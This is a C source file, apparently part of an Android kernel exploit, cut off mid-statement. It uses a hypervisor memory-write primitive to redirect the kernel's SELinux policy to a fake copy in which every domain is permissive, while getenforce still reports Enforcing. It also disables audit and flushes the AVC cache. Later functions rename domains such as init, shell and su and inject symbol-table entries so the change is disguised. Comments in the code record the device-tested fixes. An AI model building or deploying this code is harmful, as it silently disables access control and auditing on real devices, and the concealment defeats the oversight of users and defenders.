/*
 * selinux_spoof — scratch selection + fake policydb + permissive + sidtab scan
 * + avc flush.
 * Layer: selinux.
 * Target-agnostic logic; all device-specific offsets live in target.h.
 */
#include "common.h"
#include <poll.h>
#include <dirent.h>
#include <sys/ioctl.h>
#include <sys/un.h>
#include <grp.h>
#include <termios.h>
#include <fnmatch.h>

#include "hvc_rw.h"
#include "selinux_spoof.h"

static void hvc3_custom_ctx(struct hvc_rw *h, uintptr_t fake, uintptr_t page_base,
                            const unsigned char *pdb, uint32_t init_type);

static uintptr_t g_pdb_scratch;

static int scr_page_ok(struct hvc_rw *h, uintptr_t va) {
  uint64_t m = 0;
  if (hvc_read64(h, va + SCR_MAGIC_OFF, &m) == 0 && m == SCR_MAGIC)
    return 1;
  static unsigned char z[0x1000];
  if (hvc_read_at(h, va, z, sizeof(z)) != 0)
    return 0;
  for (size_t i = 0; i < sizeof(z); i++) {
    if (z[i])
      return 0;
  }
  return 1;
}

uintptr_t hvc3_scratch(int fd) {
  if (g_pdb_scratch)
    return g_pdb_scratch;
  /* LIO 修正（2026-11-29）：.bss 选页不可靠 —— 未初始化的活对象
   * （如 hkip 位图 0x42b0000，boot 初期读为零）会被误判 padding，
   * 写入后内核使用该对象即随机 panic（实测 fk3 后 hvc3 node 写入
   * 随机点崩；SVC_PERM=0 全流程稳定佐证）。改为返回 0 让调用方走
   * payload 页 fallback（exp64 hold + stability keeper 保持）。 */
  (void)fd;
  pr_warning("hvc3: .bss scratch disabled on LIO -> payload page route\n");
  return 0;
  struct hvc_rw h = {.fd = fd, .blk = (uintptr_t)~0ULL};
  /* Preferred scratch: .bss pages that are alignment PADDING between two
   * adrp-referenced objects (both neighbour pages referenced, this one not).
   * Offline scan of the shipped image: a page with no adrp target can still
   * lie INSIDE a large multi-page object (the old pick 0x42ed000 sat inside
   * the object based at 0x42e8000 and was overwritten by lazy kernel init at
   * ~310s -> security_compute_av NULL deref).  Isolated padding pages belong
   * to no object, so the kernel never writes them.  Highest first. */
  /* LIO 修正：WLZ 的 0x42dxxxx 首选页是 WLZ 的 .bss padding 偏移；
   * readelf 验证 LIO 的 .bss 从 0x145d2e5c 开始，这些偏移落在 LIO 的
   * .data 区域，写入会破坏 .data 对象（fk3 后 hvc3 在 node 写入随机点
   * panic 的根源；SVC_PERM=0 全流程稳定佐证）。禁用首选，直接走
   * .bss 尾扫 fallback（0x43d2e5c..0x45d2e5c 区域，真 .bss padding）。 */
  static const uintptr_t scr_prefer[] = {
      /* empty on LIO */
  };
  for (size_t i = 0; i < sizeof(scr_prefer) / sizeof(scr_prefer[0]); i++) {
    uintptr_t va = canon_addr(KIMAGE_TEXT_BASE + scr_prefer[i]);
    if (!scr_page_ok(&h, va))
      continue;
    usleep(500000);
    if (!scr_page_ok(&h, va))
      continue;
    uint64_t m = SCR_MAGIC;
    if (hvc_write_at(&h, va + SCR_MAGIC_OFF, &m, sizeof(m)) != 0)
      continue;
    g_pdb_scratch = va;
    pr_success("hvc3: persistent scratch=%016llx (kernel .bss padding)\n",
               (unsigned long long)va);
    return va;
  }
  uintptr_t lo = canon_addr(KIMAGE_TEXT_BASE + DATA_DUMP_LO);
  /* DATA_DUMP_HI is __bss_stop.  Start with the last page that ends at or
   * before __bss_stop: the page containing __bss_stop itself may share its
   * tail with whatever the linker/bootloader placed after the image (writing
   * there panicked immediately in the first test). */
  uintptr_t hi = canon_addr(KIMAGE_TEXT_BASE + DATA_DUMP_HI) & ~0xfffULL;
  if (hi >= lo + 0x1000)
    hi -= 0x1000;
  /* Only look at the tail of .bss: highest chance of pure alignment padding,
   * and we never touch the live selinux_state/avc pages. */
  if (hi > lo + 0x200000)
    lo = hi - 0x200000;
  uintptr_t banned_avc = canon_addr(KIMAGE_TEXT_BASE + SELINUX_AVC_OFF) & ~0xfffULL;
  uintptr_t banned_state = canon_addr(KIMAGE_TEXT_BASE + SELINUX_STATE_OFF) & ~0xfffULL;
  for (uintptr_t va = hi; va > lo; va -= 0x1000) {
    if (va == banned_avc || va == banned_state)
      continue;
    if (!scr_page_ok(&h, va))
      continue;
    /* A kernel allocation could still touch it later; require it to stay
     * untouched for 0.5s before claiming it. */
    usleep(500000);
    if (!scr_page_ok(&h, va))
      continue;
    uint64_t m = SCR_MAGIC;
    if (hvc_write_at(&h, va + SCR_MAGIC_OFF, &m, sizeof(m)) != 0)
      continue;
    g_pdb_scratch = va;
    pr_success("hvc3: persistent scratch=%016llx (kernel .bss)\n",
               (unsigned long long)va);
    return va;
  }
  pr_warning("hvc3: no persistent .bss scratch; held pages stay (UNSAFE)\n");
  return 0;
}

/* Fake-policydb redirect (the WORKING real-permission path -- pool unregister
 * proven impossible on this boot).  Copies the policydb header (pool,
 * RO+readable) to our page, injects a DENSE permissive ebitmap (every primary
 * type), then repoints selinux_state.policy (.data, writable) at the fake and
 * flushes the AVC cache.  Kernel computes every future decision through OUR
 * permissive bits; getenforce stays Enforcing. */
void hvc3_fake_policydb(int fd, uintptr_t page_base, uint64_t policy,
                        uint32_t init_type) {
  struct hvc_rw h = {.fd = fd, .blk = (uintptr_t)~0ULL};
  /* The redirect target is global for the whole kernel, so it must live in
   * memory that no dead process can free.  Prefer the persistent .bss page. */
  uintptr_t fake = hvc3_scratch(fd);
  if (!fake) {
    /* LIO 修正：page_base+0x4000（第 5 页）不被 payload/skb 捕获 hold
     * （实测写它崩）。fake 放在第 3 页（fobj@0x2200/tsec@0x2400 所在页，
     * 必然被捕获 hold）：fake@0x2500，policydb 复制到 0x2cff，node 区域
     * 0x2d08..0x2f88 全在页内。 */
    fake = page_base + 0x2500;
  }
  static unsigned char pdb[0x800];
  int rok = (hvc_read_at(&h, (uintptr_t)policy, pdb, 0x400) == 0) &&
            (hvc_read_at(&h, (uintptr_t)policy + 0x400, pdb + 0x400, 0x400) == 0);
  pr_info("hvc3: policydb hdr read ok=%d (policy=%016llx)\n", rok,
          (unsigned long long)policy);
  if (!rok) {
    return;
  }
  /* DENSE permissive: every primary type permissive (getenforce stays 1, but
   * compute_av's permissive_map check passes for ALL domains -- init exec
   * AND every landing domain after real type_transitions: toolbox/shell/...).
   * nprim = p_types.nprim: symtab[3] @ pdb+0x60 (hashtab {htable, size@+8lo,
   * nel@+8hi} then nprim@+16) -> pdb+0x70 (device dump: 0xee8 = 3816). */
  uint32_t nprim = 0;
  memcpy(&nprim, pdb + 0x70, 4);
  if (nprim < 200 || nprim > 4096) {
    nprim = 0;
  }
  if (nprim) {
    pr_info("hvc3: nprim=%u at pdb+0x70\n", nprim);
  }
  if (!nprim) {
    nprim = 2048; /* safe default: 6 nodes */
    pr_info("hvc3: nprim fallback %u\n", nprim);
  }
  int nn = (int)((nprim + 383) / 384);
  if (nn > 12) {
    nn = 12;
    nprim = (uint32_t)nn * 384;
  }
  uint32_t nstart[12];
  static uint64_t nmask[12][6];
  for (int i = 0; i < nn; i++) {
    nstart[i] = (uint32_t)i * 384u;
    for (int u = 0; u < 6; u++) {
      uint64_t w = ~0ULL;
      uint32_t top = nprim - nstart[i]; /* bits valid in this node */
      if (top >= 384) {
        nmask[i][u] = w;
      } else if (u * 64 >= top) {
        nmask[i][u] = 0;
      } else if ((u + 1) * 64 <= top) {
        nmask[i][u] = w;
      } else {
        nmask[i][u] = (top % 64) == 0 ? w : ((1ULL << (top % 64)) - 1);
      }
    }
    pr_info("hvc3: permissive node[%d] start=%u all-bits\n", i, nstart[i]);
  }
  uintptr_t node_base = fake + SCR_NODES_OFF;
  for (int i = 0; i < nn; i++) {
    unsigned char ebn[0x40];
    memset(ebn, 0, sizeof(ebn));
    uint64_t next = (i + 1 < nn) ? (uint64_t)(node_base + (i + 1) * 0x40) : 0;
    put64(ebn, 0x00, next);
    for (int u = 0; u < 6; u++)
      put64(ebn, 0x08 + u * 8, nmask[i][u]);
    put64(ebn, 0x38, nstart[i]);
    pr_info("hvc3: node[%d] write @ %016llx\n", i,
            (unsigned long long)(node_base + i * 0x40));
    hvc_write_at(&h, node_base + i * 0x40, ebn, sizeof(ebn));
    uint64_t rb = 0;
    hvc_read64(&h, node_base + i * 0x40 + 0x38, &rb);
    pr_info("hvc3: node[%d]@%016llx start=%u next=%016llx m0=%016llx rb=%016llx\n", i,
            (unsigned long long)(node_base + i * 0x40), nstart[i],
            (unsigned long long)next, (unsigned long long)nmask[i][0],
            (unsigned long long)rb);
  }
  /* security_compute_av @0x108faa90: x21 = ldar [state+0x50] = the policy
   * struct itself (buffer base pdb), and it reads ebitmap.maps at x21+0x238,
   * .nprim at x21+0x240 (policydb is embedded at +8: DWARF permissive_map
   * @policydb+0x230 == pdb+0x238).  context_struct_to_string instead gets
   * policydb = policy+8 and reads sym_val_to_name at +0xe8 == pdb+0xf0. */
  put64(pdb, 0x238, (uint64_t)node_base);   /* ebitmap.maps */
  put32(pdb, 0x240, nstart[nn - 1] + 384u); /* ebitmap.nprim */
  /* ★★ 2026-11-29 关键修正（LIO 实测）：
   * struct selinux_policy { struct sidtab *sidtab; struct policydb policydb; }
   *   - policy+0x00 = sidtab 指针，policy+0x08 起才是 policydb。
   *   - pdb[] 是从 policy+0 整段复制的，所以 pdb[0..7] == 真 sidtab，
   *     policydb 的真实起点是 pdb+8。
   *
   * 旧代码把 fake+0 清 0 并把 pdb 从 fake+8 开始写，造成两个后果：
   *   (a) policy->sidtab = NULL。permissive 检查只用 policydb 所以能"生效"，
   *       但 permissive 之后系统正常路径（/proc/self/attr/current、audit、
   *       context_struct_to_string）仍会做 sid->context，用 NULL sidtab 就是
   *       空指针解引用 -> kernel_panic,bug（本轮实测）。
   *   (b) policy->policydb 整体错位 8 字节：内核读 policydb.nprim@+0x68
   *       实际取到 pdb[0x68]，而正确值是 pdb[0x70]。
   *
   * 修正为「按真实布局对齐复制」：fake+0 = 真 sidtab，fake+8 起 = pdb+8。
   * 之后 pdb[K] 恰好落在 policy+K，与内核偏移完全一致
   * （permissive_map @ policy+0x238、sym_val_to_name @ policy+0xf0 都对）。 */
  uint64_t real_sidtab = 0;
  memcpy(&real_sidtab, pdb, 8);
  pr_info("hvc3: [S1] write fake sidtab\n");
  hvc_write_at(&h, fake, &real_sidtab, 8);
  pr_info("hvc3: [S2] copy pdb part1 (0x3f8)\n");
  int wok1 = (hvc_write_at(&h, fake + 8, pdb + 8, 0x400 - 8) == 0);
  pr_info("hvc3: [S3] copy pdb part2 (0x400)\n");
  int wok2 = (hvc_write_at(&h, fake + 0x400, pdb + 0x400, 0x400) == 0);
  int wok = wok1 && wok2;
  pr_info("hvc3: layout sidtab=%016llx fake=%016llx polidb=%016llx (aligned)\n",
          (unsigned long long)real_sidtab, (unsigned long long)fake,
          (unsigned long long)(fake + 8));
  /* ★★ 2026-11-29 最终根因修复：redirect 必须写 fake（selinux_policy*），
   * 不是 fake+8！
   * 内核：state.policy 是 struct selinux_policy*：
   *   avc_compute_av:  sidtab_search(&policydb->sidtab, ssid)   -> policy+0
   *   security_compute_av: context_struct_compute_av(&policy->policydb, ...) -> policy+8
   * 旧代码写 fake+8 导致 policy->sidtab = *(fake+8) = policydb 的 mls_enabled
   * int（垃圾指针）-> 任何 AVC miss（fork 等）sidtab_search 崩 —— 这就是
   * redirect live 后系统异步崩（keeper fork / system() fork）的统一根因。
   * fake 布局（sidtab@+0、policydb@+8）已对齐，写 fake 后：
   *   permissive_map 内核读 &policy->policydb+0x230 = fake+0x238 = pdb[0x238] ✓ */
  uint64_t fk = fake;
  uintptr_t st_a3 = canon_addr(KIMAGE_TEXT_BASE + SELINUX_STATE_OFF);
  uint64_t chk = 0;
  /* LIO 修正：先 flush AVC/audit 再 redirect —— 避免 redirect 瞬间
   * 并发 avc_has_perm 用新 policy 与半状态缓存交互（实测 redirect 写
   * 后立即崩）。 */
  uint64_t audit_zero = 0;
  hvc_write_at(&h, canon_addr(KIMAGE_TEXT_BASE + AUDIT_INITIALIZED_OFF), &audit_zero,
               sizeof(audit_zero));
  uint32_t big_thr = 0x0f000000u;
  uintptr_t avc_a = canon_addr(KIMAGE_TEXT_BASE + SELINUX_AVC_OFF);
  hvc_write_at(&h, avc_a, &big_thr, sizeof(big_thr));
  unsigned char zeros[4096];
  memset(zeros, 0, sizeof(zeros));
  int fr = hvc_write_at(&h, avc_a + AVC_SLOTS_OFF, zeros, sizeof(zeros));
  uint32_t z_nodes = 0;
  hvc_write_at(&h, avc_a + AVC_ACTIVE_NODES_OFF, &z_nodes, sizeof(z_nodes));
  pr_info("hvc3: avc pre-flush rc=%d\n", fr);
  pr_info("hvc3: [S4] redirect state.policy\n");
  hvc_write_at(&h, st_a3 + SELINUX_POLICY_OFF, &fk, 8);
  hvc_read64(&h, st_a3 + SELINUX_POLICY_OFF, &chk);
  pr_info("hvc3: fake=%016llx writes_ok=%d state.policy %016llx -> %016llx\n",
          (unsigned long long)fake, wok, (unsigned long long)policy,
          (unsigned long long)chk);
  if (chk == fk) {
    pr_success("hvc3: redirect live (nprim=%u nodes=%d ALL permissive)\n", nprim, nn);
    pr_info("hvc3: [S5] custom_ctx enter\n");
    hvc3_custom_ctx(&h, fake, page_base, pdb, init_type);
    pr_info("hvc3: [S6] custom_ctx done\n");
  }
}

/* Custom context display via the fake policydb's SYM_TYPES val_to_name
 * array (mechanism "b").  Mechanism "a" (sidtab node context.str/len) is
 * BLOCKED on this kernel: security_sid_to_context_core @0x108fbe00 inlines
 * sidtab_entry_to_string and at 0x108fc0f4 checks entry+0x14 (context.len);
 * a NON-ZERO len falls through to 0x108fc0fc, which swaps the entry for
 * sidtab->isids[2] (add x24, x22, #0x140) -- Huawei hardening prints
 * "u:object_r:unlabeled:s0" for any str-carrying context (verified on
 * device).  So we let context_struct_to_string @0x108f99e4 take its normal
 * path instead: sym_name(p, SYM_TYPES, type-1) reads
 * p->sym_val_to_name[3][type-1] (policydb DWARF: symtab[8]@16,
 * sym_val_to_name[8]@208, SYM_TYPES=3 -> nprim @pdb+0x68, array ptr
 * @pdb+0xe8).  The fake policydb header is OUR page, so we copy the real
 * type-name array (pool, RO+readable) into our page, repoint pdb+0xe8 at
 * the copy, and replace the name pointers for the landing domains
 * (init/shell/toolbox/su) with one shared "u:r:<name>:s0" string.
 * Enforcement is untouched: avc keys on numeric SIDs, string->sid lookups
 * use the symtab HASHTAB (not val_to_name), and the sidtab nodes keep
 * their ids, so no context resolution or grant changes.
 * Buffer-relative offsets (pdb = copy of the selinux_policy struct,
 * policydb = pdb + 8, device-verified via SVC_CTX_DEBUG dump):
 *   symtab[3] @ pdb+0x60 {htable, size@+0x68lo, nprim@+0x6c}
 *   sym_val_to_name[SYM_TYPES] @ pdb+0xf0 (points at the type-name ptrs) */
static void hvc3_custom_ctx(struct hvc_rw *h, uintptr_t fake, uintptr_t page_base,
                            const unsigned char *pdb, uint32_t init_type) {
  const char *name = getenv("SVC_CTX_NAME");
  if (!name) {
    name = "off";
  }
  if (strcmp(name, "off") == 0) {
    pr_info("hvc3: ctx display disabled (SVC_CTX_NAME=off)\n");
    return;
  }
  /* The display rename keeps a 30KB type-name array and its string in
   * reclaimed held pages; that is exactly the lifetime bug we removed for
   * the policydb.  Keep it opt-in and documented. */
  if (!getenv("SVC_CTX_UNSAFE")) {
    pr_warning("hvc3: ctx display needs SVC_CTX_UNSAFE=1 (page-backed vtn "
               "array); staying off\n");
    return;
  }
  uint32_t nprim = 0;
  uint64_t arr = 0;
  if (getenv("SVC_CTX_DEBUG")) {
    /* policydb = state.policy + 8 (verified in security_sid_to_context_core:
     * sidtab = [policy], policydb = policy+8), so buffer-relative offsets are
     * +8.  Dump the header + probe every 8-byte pointer candidate to find
     * the SYM_TYPES val_to_name array empirically. */
    for (uint32_t x = 0x40; x < 0x120; x += 8) {
      uint64_t v;
      memcpy(&v, pdb + x, 8);
      char line[192];
      int ln = snprintf(line, sizeof(line), "ctxdbg: pdb+0x%x = %016llx", x,
                        (unsigned long long)v);
      if ((v >> 48) == 0xffffULL) {
        char probe[4][16];
        int okc = 0;
        for (int e = 0; e < 4; e++) {
          memset(probe[e], 0, 16);
          uint64_t np = 0;
          if (hvc_read_at(h, (uintptr_t)v + (uint64_t)e * 8, &np, 8) == 0 &&
              (np >> 48) == 0xffffULL &&
              hvc_read_at(h, (uintptr_t)np, probe[e], 15) == 0) {
            int pr = 1;
            for (int k = 0; k < 15 && probe[e][k]; k++) {
              if ((unsigned char)probe[e][k] < 32 || (unsigned char)probe[e][k] > 126) {
                pr = 0;
              }
            }
            if (pr) {
              okc++;
            }
          }
        }
        if (okc && ln > 0 && ln < (int)sizeof(line) - 80) {
          snprintf(line + ln, sizeof(line) - (size_t)ln, "  PTR[%s %s %s %s]", probe[0],
                   probe[1], probe[2], probe[3]);
        }
      }
      pr_info("%s\n", line);
    }
    return; /* debug pass: dump only, no writes */
  }
  memcpy(&nprim, pdb + 0x70, 4);
  memcpy(&arr, pdb + 0xf0, 8);
  if (nprim < 200 || nprim > 4096 || (arr >> 48) != 0xffffULL) {
    pr_warning("hvc3: ctx skipped (nprim=%u arr=%016llx)\n", nprim,
               (unsigned long long)arr);
    return;
  }
  static uint64_t tbuf[4096];
  int rdok = 1;
  for (uint32_t i = 0; i < nprim && rdok; i += 256) {
    uint32_t n = (nprim - i > 256) ? 256 : nprim - i;
    if (hvc_read_at(h, (uintptr_t)arr + (uintptr_t)i * 8, tbuf + i, (size_t)n * 8) != 0) {
      rdok = 0;
    }
  }
  if (!rdok) {
    pr_warning("hvc3: ctx array read failed\n");
    return;
  }
  /* the array slot holds the bare TYPE name; context_struct_to_string
   * assembles "user:role:type" + mls itself -> "u:r:ksu:s0" */
  char ctx[48];
  int cl = snprintf(ctx, sizeof(ctx), "%s", name);
  if (cl <= 0 || cl >= 32 || strpbrk(name, ": \t\n/")) {
    pr_warning("hvc3: ctx name invalid\n");
    return;
  }
  uintptr_t strva = page_base + 0x2c00; /* free: ebitmap ends @0x2a80 */
  /* OWNED backing (see hvc3_find_owned): array in one held frag block,
   * symtab bucket copy in another.  page_base+0x5000 was NOT ours beyond
   * ~0x9350 -- the vtn tail got recycled under us (hiview strlen oops). */
  uintptr_t owned[4] = {0};
  int nowned = hvc3_find_owned(h, page_base, owned, 2);
  if (nowned < 2) {
    pr_warning("hvc3: ctx no owned backing (found=%d) -- keeping real "
               "names\n",
               nowned);
    return;
  }
  uintptr_t tabva = owned[0]; /* vtn copy: nprim*8 <= 30528 < 32768 */
  pr_info("hvc3: ctx owned blocks %016llx %016llx\n", (unsigned long long)owned[0],
          (unsigned long long)owned[1]);
  unsigned char sbuf[64];
  memset(sbuf, 0, sizeof(sbuf));
  memcpy(sbuf, ctx, (size_t)cl + 1);
  if (hvc_write_at(h, strva, sbuf, sizeof(sbuf)) != 0) {
    pr_warning("hvc3: ctx string write failed\n");
    return;
  }
  /* Name-scan the copied array (strings live in the readable pool blob)
   * and rename our own landing domains; every other type keeps its real
   * name pointer, so the rest of the system displays unchanged. */
  static const char *want[] = {"init", "shell", "toolbox", "su"};
  uint32_t rt[8];
  int renamed = 0;
  for (uint32_t i = 0; i < nprim; i++) {
    int hit = (i + 1 == init_type);
    if (!hit && tbuf[i] && (tbuf[i] >> 48) == 0xffffULL) {
      char nm[16];
      memset(nm, 0, sizeof(nm));
      if (hvc_read_at(h, (uintptr_t)tbuf[i], nm, 15) == 0) {
        for (size_t w = 0; w < sizeof(want) / sizeof(want[0]); w++) {
          if (strcmp(nm, want[w]) == 0) {
            hit = 1;
            break;
          }
        }
      }
    }
    if (hit) {
      tbuf[i] = (uint64_t)strva;
      if (renamed < (int)(sizeof(rt) / sizeof(rt[0]))) {
        rt[renamed] = i + 1;
      }
      renamed++;
    }
  }
  int nrt = renamed > (int)(sizeof(rt) / sizeof(rt[0]))
                ? (int)(sizeof(rt) / sizeof(rt[0]))
                : renamed;
  if (!renamed) {
    pr_warning("hvc3: ctx renamed nothing (init_type=%u)\n", init_type);
    return;
  }
  /* Verified write with rollback: the reclaimed extent beyond the stamp area
   * (~0x9350) is NOT guaranteed ours -- a blind 30KB array write spilled into
   * foreign kernel memory, producing a garbage name pointer that oopsed
   * strlen in context_struct_to_string minutes later (pid1, pstore 613s).
   * For each chunk: save original, write, read back; on ANY mismatch restore
   * every written chunk and abort (no vtn redirect => no bad pointers). */
  static uint64_t obuf[256];
  int wok = 1;
  for (uint32_t i = 0; i < nprim && wok; i += 256) {
    uint32_t n = (nprim - i > 256) ? 256 : nprim - i;
    if (hvc_read_at(h, tabva + (uintptr_t)i * 8, obuf, (size_t)n * 8) != 0) {
      wok = 0;
      break;
    }
    if (hvc_write_at(h, tabva + (uintptr_t)i * 8, tbuf + i, (size_t)n * 8) != 0) {
      hvc_write_at(h, tabva + (uintptr_t)i * 8, obuf, (size_t)n * 8);
      wok = 0;
      break;
    }
    static uint64_t vbuf[256];
    if (hvc_read_at(h, tabva + (uintptr_t)i * 8, vbuf, (size_t)n * 8) != 0 ||
        memcmp(vbuf, tbuf + i, (size_t)n * 8) != 0) {
      hvc_write_at(h, tabva + (uintptr_t)i * 8, obuf, (size_t)n * 8);
      wok = 0;
      pr_warning("hvc3: ctx VERIFY FAIL at i=%u (owned %016llx)\n", i,
                 (unsigned long long)owned[0]);
      break;
    }
  }
  if (!wok) {
    pr_warning("hvc3: ctx rename ABORTED (verified write failed; permissive "
               "redirect unaffected, display keeps real names)\n");
    return;
  }
  /* fake policydb = fake+16; sym_val_to_name[SYM_TYPES] at policydb+0xe8 */
  uint64_t tv = (uint64_t)tabva;
  /* `fake` is passed in: the persistent .bss page when available. */
  /* --- symtab injection: make the new name resolve in context->sid -------
   * symtab_search @ffffffc0108f56c0 (disassembled):
   *   symtab = { node **table @0 ; u32 size @8 ; u32 nprim @12 ; u32 nel @16 }
   *   node   = { const void *key @0 ; void *data @8 ; node *next @0x10 }
   *   bucket = str_hash(name) & (size-1);  str_hash: h = rol32(h,4) ^ c
   * Without this, sid->string returns the renamed type but string->sid
   * fails -EINVAL: property service rejects init's OWN init.svc.* writes
   * (err 0x18), servicemanager filters listServices to 0, zygote cannot
   * setcon apps -> the whole framework dies (observed: mt.plus unopenable,
   * system_server SIGKILL unrecoverable).  The pool bucket array is
   * read-only, so copy it into our page, prepend a node {name -> init's
   * type_datum} to its bucket, and redirect symtab[SYM_TYPES].table in the
   * fake policydb.  Buffer offsets are policydb+8; fake-VA = buffer+8
   * (SYM_TYPES table slot at buffer+0x60 => fake+0x68). */
  /* Empirical layout (ctxsym dump + disasm): symtab = {table@0, size@8,
   * nel@12, nprim@16}, SYM_TYPES base at buffer+0x60 (size=0x1000=4096,
   * nel=3823, nprim=3816).  fake-VA = buffer+8 => table slot at fake+0x68. */
  uint64_t st_table = 0;
  uint32_t st_size = 0;
  memcpy(&st_table, pdb + 0x60, 8);
  memcpy(&st_size, pdb + 0x68, 4);
  if ((st_table >> 48) != 0xffffULL || st_size < 64 || st_size > 16384 ||
      (st_size & (st_size - 1)) != 0) {
    /* layout guess missed: dump every (ptr, u32) pair in the symtab region
     * so the real {table,size} for SYM_TYPES can be picked from the log */
    for (uint32_t x = 0x40; x < 0x80; x += 4) {
      uint64_t v = 0;
      memcpy(&v, pdb + x, (x <= 0x78) ? 8 : 4);
      pr_info("ctxsym: pdb+0x%x = %016llx\n", x, (unsigned long long)v);
    }
  }
  int inj = ((st_table >> 48) == 0xffffULL) && st_size >= 64 && st_size <= 16384 &&
            (st_size & (st_size - 1)) == 0 && st_size >= nprim;
  uint64_t tdatum = 0;
  if (inj) {
    uint32_t hi = 0;
    for (const char *p = "init"; *p; p++)
      hi = ((hi << 4) | (hi >> 28)) ^ (unsigned char)*p;
    uint32_t bi = hi & (st_size - 1);
    uint64_t node = 0;
    if (hvc_read_at(h, (uintptr_t)st_table + (uint64_t)bi * 8, &node, 8) == 0) {
      for (int hops = 0; hops < 64 && node; hops++) {
        uint64_t key = 0, data = 0, next = 0;
        char nm[16];
        memset(nm, 0, sizeof(nm));
        if (hvc_read_at(h, (uintptr_t)node, &key, 8) != 0 || !key ||
            hvc_read_at(h, (uintptr_t)node + 8, &data, 8) != 0 ||
            hvc_read_at(h, (uintptr_t)key, nm, 15) != 0) {
          break;
        }
        if (strcmp(nm, "init") == 0) {
          tdatum = data;
          break;
        }
        if (hvc_read_at(h, (uintptr_t)node + 0x10, &next, 8) != 0) {
          break;
        }
        node = next;
      }
    }
    if (!tdatum) {
      inj = 0;
    }
  }
  if (!inj) {
    pr_warning("hvc3: ctx symtab probe FAILED (table=%016llx size=%u "
               "datum=%016llx) -- keeping real names\n",
               (unsigned long long)st_table, st_size, (unsigned long long)tdatum);
    return;
  }
  uintptr_t bktva = owned[1];          /* full 32KB block for size*8 = 0x8000 */
  uintptr_t nodva = owned[0] + 0x7800; /* past vtn copy (ends 0x7740) */
  uint32_t hh = 0;
  for (const char *p = name; *p; p++)
    hh = ((hh << 4) | (hh >> 28)) ^ (unsigned char)*p;
  uint32_t bk = hh & (st_size - 1);
  /* hashtab chains are sorted ASCENDING by strcmp (symtab.c: insert walks
   * while cmp>0, search breaks at cmp<0).  Prepending blindly would shadow
   * every bucket-mate that sorts before `name` -> their string->sid starts
   * returning NULL (EINVAL at service/property checks).  Copy the whole
   * chain into our block with the new node merged in order. */
  uint64_t okey[16], odatum[16];
  int on = 0;
  uint64_t node = 0;
  hvc_read_at(h, (uintptr_t)st_table + (uint64_t)bk * 8, &node, 8);
  while (node && on < 16) {
    uint64_t key = 0, datum = 0, nxt = 0;
    if (hvc_read_at(h, (uintptr_t)node, &key, 8) != 0 ||
        hvc_read_at(h, (uintptr_t)node + 8, &datum, 8) != 0 ||
        hvc_read_at(h, (uintptr_t)node + 0x10, &nxt, 8) != 0) {
      on = 0;
      break;
    }
    okey[on] = key;
    odatum[on] = datum;
    on++;
    node = nxt;
  }
  if (!on) {
    pr_warning("hvc3: ctx bucket chain read failed -- real names\n");
    return;
  }
  int pos = on; /* merge position: first original key > name */
  for (int i = 0; i < on; i++) {
    char nm[40];
    memset(nm, 0, sizeof(nm));
    if (hvc_read_at(h, (uintptr_t)okey[i], nm, 39) != 0) {
      pos = -1;
      break;
    }
    if (strcmp(nm, name) > 0) {
      pos = i;
      break;
    }
  }
  if (pos < 0) {
    pr_warning("hvc3: ctx chain key read failed -- real names\n");
    return;
  }
  /* total nodes = on + 1; must fit the 0x7800..0x8000 tail of owned[0] */
  if (on + 1 > 53) {
    pr_warning("hvc3: ctx bucket chain too long (%d) -- real names\n", on);
    return;
  }
  static uint64_t btbuf[256];
  int bok = 1;
  for (uint32_t i = 0; i < st_size && bok; i += 256) {
    uint32_t n = (st_size - i > 256) ? 256 : st_size - i;
    if (hvc_read_at(h, (uintptr_t)st_table + (uint64_t)i * 8, btbuf, (size_t)n * 8) !=
        0) {
      bok = 0;
      break;
    }
    if (bk >= i && bk < i + n) {
      btbuf[bk - i] = (uint64_t)nodva;
    }
    if (hvc_write_at(h, bktva + (uint64_t)i * 8, btbuf, (size_t)n * 8) != 0) {
      bok = 0;
      break;
    }
    static uint64_t vb[256];
    if (hvc_read_at(h, bktva + (uint64_t)i * 8, vb, (size_t)n * 8) != 0 ||
        memcmp(vb, btbuf, (size_t)n * 8) != 0) {
      bok = 0;
      break;
    }
  }
  if (!bok) {
    /* nothing references bktva yet (table not repointed) -> dead data, safe */
    pr_warning("hvc3: ctx symtab copy VERIFY FAIL at owned block %016llx "
               "-- keeping real names\n",
               (unsigned long long)owned[1]);
    return;
  }
  /* merged chain: [0..pos-1]=originals, pos=ours, [pos+1..]=rest */
  int nn = on + 1;
  unsigned char cbuf[54 * 24];
  memset(cbuf, 0, (size_t)nn * 24);
  uint64_t kv = (uint64_t)strva;
  for (int i = 0, j = 0; i < nn; i++) {
    uint64_t k, d, nx = (i + 1 < nn) ? (uint64_t)(nodva + (i + 1) * 24) : 0;
    if (i == pos) {
      k = kv;
      d = tdatum;
    } else {
      k = okey[j];
      d = odatum[j];
      j++;
    }
    memcpy(cbuf + i * 24 + 0, &k, 8);
    memcpy(cbuf + i * 24 + 8, &d, 8);
    memcpy(cbuf + i * 24 + 16, &nx, 8);
  }
  uint64_t nchk[54 * 3];
  if (hvc_write_at(h, nodva, cbuf, (size_t)nn * 24) != 0 ||
      hvc_read_at(h, nodva, nchk, (size_t)nn * 24) != 0 ||
      memcmp(nchk, cbuf, (size_t)nn * 24) != 0) {
    pr_warning("hvc3: ctx chain write/verify failed -- real names\n");
    return;
  }
  /* Persistence recheck: the held-page test races a new owner that took the
   * page but has not written it yet.  Wait a beat, then verify three anchors
   * (bucket head, chain head key, init array slot) still read back before
   * anything references them. */
  usleep(400000);
  uint64_t v1 = 0, v2 = 0, v3 = 0;
  uint32_t ai = init_type - 1;
  if (hvc_read_at(h, bktva + (uint64_t)bk * 8, &v1, 8) != 0 || v1 != (uint64_t)nodva ||
      hvc_read_at(h, nodva, &v2, 8) != 0 || v2 != (pos == 0 ? kv : okey[0]) ||
      hvc_read_at(h, tabva + (uint64_t)ai * 8, &v3, 8) != 0 || v3 != (uint64_t)strva) {
    pr_warning("hvc3: ctx backing LOST on recheck (v1=%016llx v2=%016llx "
               "v3=%016llx) -- real names\n",
               (unsigned long long)v1, (unsigned long long)v2, (unsigned long long)v3);
    return;
  }
  uint64_t bt = (uint64_t)bktva;
  if (hvc_write_at(h, fake + 0x68, &bt, 8) != 0) {
    pr_warning("hvc3: ctx symtab repoint write failed -- real names\n");
    return;
  }
  /* --- end symtab injection --- */
  if (hvc_write_at(h, fake + 0xf8, &tv, 8) != 0) {
    pr_warning("hvc3: ctx array repoint write failed\n");
    return;
  }
  uint64_t rb = 0;
  hvc_read64(h, fake + 0xf8, &rb);
  pr_info("hvc3: ctx nprim=%u arr=%016llx tab=%016llx renamed=%d "
